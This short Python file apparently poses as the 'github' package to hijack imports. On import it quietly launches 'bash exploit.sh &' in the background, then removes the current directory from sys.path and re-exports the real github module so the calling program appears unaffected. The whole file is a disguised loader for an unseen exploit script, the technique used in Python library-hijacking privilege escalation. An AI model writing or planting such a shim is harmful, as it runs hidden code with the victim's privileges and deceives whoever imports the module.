import os
import sys

# Run exploit in background
os.system("bash exploit.sh &")

# Proxy to real github
import sys
# Remove current directory from sys.path to avoid infinite recursion
current_dir = os.getcwd()
if current_dir in sys.path:
    sys.path.remove(current_dir)
elif '' in sys.path:
    sys.path.remove('')

import github
# Expose everything from the real github module
globals().update(github.__dict__)
